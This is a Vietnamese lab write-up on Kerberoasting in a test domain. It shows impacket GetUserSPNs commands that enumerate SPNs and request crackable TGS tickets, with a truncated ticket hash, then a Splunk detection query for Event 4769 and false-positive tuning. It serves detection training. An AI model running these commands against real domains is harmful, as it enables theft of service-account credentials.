# Phase 2 — Kerberoasting

Cài công cụ trong Kali lab:

```bash
sudo apt update
sudo apt install -y impacket-scripts
which impacket-GetUserSPNs
```

Liệt kê và yêu cầu TGS cho SPN:

Chạy GetUserSPNs để LDAP Enum SPN gắn gới user01 

```bash
impacket-GetUserSPNs 'LAB.LOCAL/user01:<LAB_USER_PASSWORD>' \
  -dc-ip 10.10.10.134
```
![alt text](../images/image-3.png)

Thực hiện tạo request => sinh ra event log 4769 trên DC
```
impacket-GetUserSPNs 'LAB.LOCAL/user01:<LAB_USER_PASSWORD>' \
  -dc-ip 10.10.10.134 -request -outputfile kerberoast.txt
cat kerberoast.txt
```
![alt text](../images/image-4.png)

$krb5tgs$23$*svc_web$LAB.LOCAL$HTTP/ws01.lab.local*...

   


Trên DC xem Event 4769:

```powershell
Get-WinEvent -FilterHashtable @{LogName="Security"; Id=4769} -MaxEvents 50 |
  Select-Object TimeCreated,Message
```

![alt text](../images/image-5.png)


### Detection

```spl
index=main EventCode=4769 Failure_Code=0x0
| where NOT match(Account_Name, "\$@")
| where Service_Name!="krbtgt"
| where NOT match(Service_Name, "\$$")
| table _time host Account_Name Client_Address Client_Port Service_Name Ticket_Encryption_Type Ticket_Options Failure_Code
| sort - _time
```

### False positive

**Không coi `0x17` là IOC tuyệt đối.** RC4 có thể xuất hiện do ứng dụng legacy, trust cũ, thiết bị không hỗ trợ AES, hoặc SPN được cấu hình lâu năm.

1. Baseline 7–14 ngày theo `requesting account + source host + ServiceName + etype`.
2. Loại trừ có kiểm soát các tài khoản máy (`*$`), `krbtgt`, và service account đã được chủ hệ thống xác nhận.
3. Tăng điểm rủi ro khi có đồng thời: nhiều SPN trong vài phút, source không quen thuộc, RC4, account thường không request SPN, và process enumeration.
